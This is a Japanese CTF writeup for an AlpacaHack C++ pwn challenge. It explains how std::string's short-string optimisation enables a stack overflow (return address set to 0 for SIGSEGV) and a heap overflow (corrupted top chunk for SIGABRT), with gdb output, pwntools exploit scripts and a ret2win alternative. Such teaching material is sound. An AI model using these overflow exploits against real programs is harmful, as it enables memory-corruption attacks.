---
title: 'Daily-AlpacaHack 「c++ pwn: string allocation」Hard Writeup'
description: 'std::string のSSO/Heap挙動を利用したBOFによる，SIGSEGV / SISABRT シグナルを発火させるPwn問題'
date: 2026-12-19 20:50:00 +0900
categories: [CyberSecurity, CTF]
tags: [alpacahack, pwn, cpp]
---

# daily_alpaca-pwn-hard-cpp_pwn_string_allocation

## Summary

本問は，`std::string` の入力サイズによってSSOとヒープが切り替わる仕様を利用して，シグナルを発火させる問題です．
Flagの前半部分は，`s` がSSOのままになるように16文字以下で確保することで **Stack-BOF** につなげ，リターンアドレスを仮想アドレス0に向けることで，`SIGSEGV` シグナルを発生させます．
後半では，`s` のSSOを無効化し，ヒープ領域に移すことで **Heap-BOF** につなげ，`s2` のヒープメタデータを壊し，`malloc()` させることで `SISABRT` を発生させます．
また，別解としてどちらも単純なret2winで解くこともできます．

> - **Category**: Pwn
> - **Description**: 2通りの方法でクラッシュさせよう!
> - **Tools & TechStack**:
> 	- C++
> 	- Pwntools
> 	- Pwndbg
> - **Release**: 2026/12/16
{: .prompt-info }

**配布ファイル**
```
.
├── chal
├── chal.cpp
├── compose.yml
├── Dockerfile
└── flag.txt

1 directory, 5 files
```

**バイナリ情報**
```shell
$ file chal           
chal: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=44425109862c4b6a902765f17fc0e7a671ada3c6, for GNU/Linux 3.2.0, not stripped

$ readelf -p .comment chal
String dump of section '.comment':
  [     0]  GCC: (Ubuntu 13.3.0-6ubuntu2~24.04.1) 13.3.0

$ checksec --file chal            
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```

---
## ソースコードを読む

`chal.cpp`
```cpp
// g++ chal.cpp -o chal -no-pie -fno-stack-protector -std=c++17

#include <cstdio>
#include <cstdlib>
#include <iostream>
#include <signal.h>

void win(int sig) {
    switch (sig) {
        case SIGSEGV: system("head -c 20  flag.txt"); break;
        case SIGABRT: system("tail -c +21 flag.txt"); break;
        default: std::cout << "wtf?"; break;
    }

    exit(0);
}

int main(void) {
    signal(SIGSEGV,win);
    signal(SIGABRT,win);
    
    std::cout << "input (1/3)" << '\n';
    std::string s;
    std::getline(std::cin, s);
    
    std::cout << "input (2/3)" << '\n';
    std::cin >> s.data();
    std::cin.ignore();
    
    std::cout << "input (3/3)" << '\n';
    std::string s2;
    std::getline(std::cin, s2);
}

__attribute__((constructor))
void setup() {
    setbuf(stdin, NULL);
    setbuf(stdout, NULL);
}
```

`signal()` によって，`SIGABRT` と `SIGSEGV` シグナルのどちらかが発生した際に，`win()` が呼び出されるように設定されています．
また，入力部が3つのフェーズに分割されています．

また，1つ気になった点があります．  
関連問題の **「c++ pwn: struct vector」や「c++ pwn: list structure」** の問題では，Canaryが有効になっていましたが，この問題のバイナリでは無効になっています．  
そのため，ret2win等のCanaryを跨ぐ攻略方法が使えます．  
加えて，**「2通りの方法でクラッシュさせよう!」** との問題文なため，`SIGSEGV` と `SIGABRT` の2種類のシグナルでクラッシュさせることが目的だとわかりました．

## `s` のバッファオーバーフロー

`std::cin >> char*` は受け取り側のバッファサイズを知りません．  
フェーズ1で入れた分で `s.size()` が確保されるため，フェーズ2でそれ以上のサイズの入力を行うと `s` の確保領域を超えてBOFになり，メモリ領域外へ書き込むことができます．

`std::string`[^1] はC++11以降，SSO (短文字列最適化) によって64bit環境では通常 **15文字まで (16文字目は `'\0'`)** をオブジェクト内部バッファに格納します．なお，15文字を境界として以下のように動作が切り替わります．

| 文字数 (`\0` 除く)        | 格納場所                                 | 内部で保持するデータ                   |
| -------------------- | ------------------------------------ | ---------------------------- |
| **0 〜 15文字** (SSO有効) | `std::string` オブジェクト自身の内側 (ローカルバッファ) | 16バイトの固定配列 (15文字 + 終端 `\0`)  |
| **16文字以上** (ヒープ移行)   | ヒープ領域                                | **確保したヒープ領域の容量(`capacity`)** |

- `_M_dataplus._M_p`: 実際の文字列データを指すポインタ．SSOの場合は内部バッファ (`_M_local_buf`) を，ヒープの場合は確保した領域を指す
- `_M_string_length`: 現在の長さ．`size()` はこの値を返す
- 共用体: 短い文字列なら `_M_local_buf` に文字列を直接格納する．
  `_S_local_capacity` は `char` の場合15で，末尾の `\0` 分を含めて16バイト．長い文字列の場合は `_M_allocated_capacity` に確保容量が入る

## エクスプロイトの作成・実装

### ペイロードに必要なアドレスを求める

このバイナリは，`g++ chal.cpp -o chal -no-pie -fno-stack-protector -std=c++17` でコンパイルされているため，`s` 等の関数内にあるローカル変数のシンボルを使えません．  
そのため，アセンブリを読み，`s` と `s2` のオフセットを探ります．
`
```nasm
$ disas main

#...
# s
   0x0000000000401372 <+91>:    lea    rax,[rbp-0x30] # s のアドレス (rbp - 0x30) を計算
   0x0000000000401376 <+95>:    mov    rdi,rax        # 第1引数 (this ポインタ)に &s をセット
   0x0000000000401379 <+98>:    call   0x401180       # std::string s; のデフォルトコンストラクタ呼び出し<_ZNSt7__cxx1112basic_stringIcSt11char_traitsIcESaIcEEC1Ev@plt>
   0x000000000040137e <+103>:   lea    rax,[rbp-0x30] # 再び s のアドレスを計算
   0x0000000000401382 <+107>:   mov    rsi,rax        # std::getline(std::cin, s) の第2引数 (s) にセット
#...
# s2 (同上)
   0x000000000040140d <+246>:   lea    rax,[rbp-0x50]
   0x0000000000401411 <+250>:   mov    rdi,rax
   0x0000000000401414 <+253>:   call   0x401180 <_ZNSt7__cxx1112basic_stringIcSt11char_traitsIcESaIcEEC1Ev@plt>
   0x0000000000401419 <+258>:   lea    rax,[rbp-0x50]
   0x000000000040141d <+262>:   mov    rsi,rax
```

`s` のアドレスが，`$rbp-0x30` であり，`s2` が `$rbp-0x50` にあることが分かりました．  
`0x50 - 0x30` でオフセットは `0x20 = 32` となりますが，アドレス位置が `s > s2` なため `s` のBOF (低->高に伸びる) では，`s2` に影響を与えることができません．

### 1. `SISSEGV`

そもそも，このバイナリはCanaryが無いため，BOFでリターンアドレスを仮想アドレス0付近に飛ばすことで，`SIGSEGV` になりそうな気がします．(Canaryがあれば，わざとCanaryを踏んで `SIGABRT` にもできる)

そのため，まずはリターンアドレスまでの距離を調べます．

#### `s` からリターンアドレスまでのオフセット

`ret` 直前の `*main+367` にbpを張り，`rsp` を確認します．
同様に `s` の先頭アドレスも調べます．

```shell
$disas main
#...
   0x000000000040147c <+357>:   call   0x4011b0 <_Unwind_Resume@plt>
   0x0000000000401481 <+362>:   mov    rbx,QWORD PTR [rbp-0x8]
   0x0000000000401485 <+366>:   leave
   0x0000000000401486 <+367>:   ret

pwndbg> b *main+367
Breakpoint 3 at 0x401485

pwndbg> x/gx $rsp
0x7fffffff85f8: 0x00007ffff722b285 # リターンアドレス: 0x00007ffff722b285

# s からリターンアドレスまでの距離
pwndbg> p $rbp-0x30 # これが s の先頭アドレス (s._M_p)
$6 = (void *) 0x7fffffff85c0

pwndbg> p $rbp-0x20 # s の先頭から0x10進んだ位置に s._M_pの指す文字列バッファ (SSOの時)
$5 = (void *) 0x7fffffff85d0

pwndbg> p 0x7fffffff85f8 - 0x7fffffff85d0
$7 = 0x28
```

| アドレス                     | 中身                      |
| ------------------------ | ----------------------- |
| `rbp-0x30` (`0x...85c0`) | `_M_p` (値は `0x...85d0`) |
| `rbp-0x28` (`0x...85c8`) | `_M_string_length`      |
| `rbp-0x20` (`0x...85d0`) | ローカルバッファ (SSO，16バイト)    |

`s` から，リターンアドレスまでのオフセットが `0x7fffffff85f8 - 0x7fffffff85d0 = 0x28 = 40` だとわかりました．
`s` から，`0x28` 離れた位置に無効な仮想アドレス `0x0` を入れれば，`SIGSEGV` を起こせるはずです．

### 2. `SISABRT`

次は，`SISABRT` を引き起こす方法を考えます．  
`SISABRT` は様々な方法で発生しますが，今回の問題で使えそうなのは，**glibcのヒープ破壊検出** によるシグナル発火です．  
フェーズ1で `s` に16文字 (16文字目は `'\0'`) を入れることでSSOが無効になり，文字列バッファがヒープ領域に移ることが利用できそうです．

ヒープを調べていないため，完全に勘ですが `s` のヒープBOFではみ出た領域と `s2` のヘッダ領域が重なることで `SIGABRT` になったりしないかなと考えました．

- **フェーズ1:** 16文字でSSOを外す
- **フェーズ2:** `s` のヒープBOFを起こし，`s2` のヘッダ位置にあるデータを壊す
- **フェーズ3:** `s2` を実際に `malloc` させる -> `SIGABRT`

**予想**
```python
    p.sendlineafter(b"input (1/3)", b"d" * 16) # d * 16 + '\0' で17文字になり，ヒープ領域に移る
    p.sendlineafter(b"input (2/3)", b"dummy" * 10) # 最初に確定させたサイズより巨大なデータを送りヒープBOFを起こす
    p.sendlineafter(b"input (3/3)", b"dummy" * 15) # 予想: s のBOFではみ出た領域と s2 のヘッダ領域が重なり，SIGABRT
```

```shell
# ローカル版: process(['./chal'])
$ python3 chal.py -a
malloc(): corrupted top size
NECT-TO-REMOTE-PLS!}

# 配布コンテナ版: remote("localhost", 1337)
$ python3 chal.py -a
malloc(): corrupted top size # フラグは出ない
```

そこで上記の適当なペイロードで実行すると，`malloc(): corrupted top size` が出力されたため，`SIGABRT` が発火したと思いましたが，なぜかFlagの後ろ半分は出力されませんでした...

ローカルバイナリでFlagが出力されたのはglibcのバージョンによる挙動差でしょうか???  
ヒープを詳しく調べる前に，どうしても挙動差が気になったため調べました．  
しかし，原因がどうしても特定できなかったため，AIに調べてもらいました．

実際に調べると原因はglibcによる挙動差ではなく，**「終了時にソケットに未読の入力が残っていると，TCPがRSTで切断され，送信待ちのFlagが捨てられる」** ためでした．以下に仕組みを記載します．

1. 3回目の `getline` は1文字ずつ読みますが，16文字目を追加するときに `malloc` が走り，そこで `abort()` してしまいます．
2. つまり `"dummy"*15 + "\n"` を送ると，**残りの60バイトがソケットの受信バッファに未読のまま** 残ります．
   しかし，それでもハンドラは動くため，`tail` がFlagを書き込みます．
3. ただし直前の `malloc` メッセージがまだ相手に届いていない(ACK待ち)なので，Nagleアルゴリズム[^2] により，この小さな書き込みは **送信キューに保留** されます．
4. あとは，そのまま `exit(0)` でソケットが閉じられます．Linuxでは，未読データを残したまま `close` するとFINではなくRSTが送られ，**送信キューの中身(Flag)は破棄** されます．

### エクスプロイトの実装

```python
import argparse
from pwn import *

elf = ELF("chal", checksec=False)
p = remote("localhost", 1337)
context.log_level = "debug"

parser = argparse.ArgumentParser(description='Exploit script')

parser.add_argument(
    '-s', action='store_true', help='SISSEGV を発生させる'
)
parser.add_argument(
    '-a', action='store_true', help='SISABRT を発生させる'
)

args = parser.parse_args()

# SISSEGV
if args.s: 
    OFFSET = 40 # s からリターンアドレスまで
    INVALID_ADDR = 0x0 # 仮想アドレス0 (NULLポインタ参照 = SIGSEGV)
    PAYLOAD = b"a" * OFFSET + p64(INVALID_ADDR)

    p.sendlineafter(b"input (1/3)", b"dummy") # SSOを有効なままにするため，16文字以下で渡す
    p.sendlineafter(b"input (2/3)", PAYLOAD) # BOFで仮想アドレス0にリターンアドレスを上書き
    p.sendlineafter(b"input (3/3)", b"dummy") # 使用しない
# SISABRT
else:
    p.sendlineafter(b"input (1/3)", b"d" * 16) # 'd' * 16 + '\0' で17文字になり，ヒープ領域に移る
    p.sendlineafter(b"input (2/3)", b"dummy" * 10) # 最初に確定させたサイズより巨大なデータを送り，ヒープBOFを起こす
    p.sendafter(b"input (3/3)", b"a" * 16) # 'a' * 16 + '\0' で17文字になり，ヒープに移ろうとして malloc() を呼ぶため，壊れた top chunk の size を読み，abort()

line = p.recvall(timeout=3)
print(line.decode(errors="replace"))
```

**実行結果**
```shell
$ python3 chal.py -s
Alpaca{FAKE-FLAG-CON

$ python3 chal.py -a
malloc(): corrupted top size
NECT-TO-REMOTE-PLS!}
```

### 別解: ret2win

```nasm
#...
   0x00000000004012d1 <+27>:    lea    rax,[rip+0xd2c]        # 0x402004, SIGSEGV
   0x00000000004012d8 <+34>:    mov    rdi,rax
   0x00000000004012db <+37>:    call   0x401130 <system@plt>
   0x00000000004012e0 <+42>:    jmp    0x40130d <_Z3wini+87>
   0x00000000004012e2 <+44>:    lea    rax,[rip+0xd30]        # 0x402019, SIGABRT
#...
```

気になったため，試してみると `win()` の各caseにリターンアドレスを向けるret2winでも解けました．

```python
from pwn import *

OFFSET = 40
for addr in (0x4012d1, 0x4012e2): # head側 (SIGSEGV) / tail側 (SIGABRT) の system() 呼び出し
    p = remote("localhost", 1337)
    p.sendlineafter(b"input (1/3)\n", b"dummy")
    p.sendlineafter(b"input (2/3)\n", b"a" * OFFSET + p64(addr))
    p.sendlineafter(b"input (3/3)\n", b"dummy")
    print(p.recvall(timeout=3))
```

**実行結果**
```shell
# 別解: ret2win
$ python3 ret2win.py
b'Alpaca{FAKE-FLAG-CON'
b'NECT-TO-REMOTE-PLS!}\n'
```

---
## Notes

### **関数シグネチャ:**

- `signal(int __sig, sighandler_t __handler)`: シグナル (Ctrl+C 割り込みや不正メモリアクセス等...) に対して，ハンドラ関数・無視・既定動作を設定する
-  `std::getline(std::istream &__is, std::string &__str, char delim)`: 入力ストリームから，区切り文字 (`'\n'` 又はEOF) までの文字列を `std::string` に1行読む込む．任意の第3引数 `delim` に区切り文字を設定可能
- `std::cin.ignore()`: 入力ストリームから文字を読み取って捨てる．引数なしで呼ぶとデフォルトで1文字だけ捨てられる

### **シグナル (Linux):**

| Signal    | 番号 (Linux) | 意味                | 発生源                                                               |
| --------- | ---------- | ----------------- | ----------------------------------------------------------------- |
| `SIGABRT` | 6          | プログラム自身による異常終了の要求 | `abort()`，`assert()` 失敗，未捕捉例外による `std::terminate()`，glibcのヒープ破壊検出 |
| `SIGSEGV` | 11         | 無効なメモリアクセス        | 未マップ領域への読み書き，NULLポインタ参照 (仮想アドレス0等)，解放済みメモリの参照，BOFなど               |

## References

[^1]: [libstdc++: basic\_string.h Source File](https://gcc.gnu.org/onlinedocs/gcc-13.3.0/libstdc++/api/a00485_source.html)

[^2]: [Nagleアルゴリズム - Wikipedia](https://ja.wikipedia.org/wiki/Nagle%E3%82%A2%E3%83%AB%E3%82%B4%E3%83%AA%E3%82%BA%E3%83%A0)
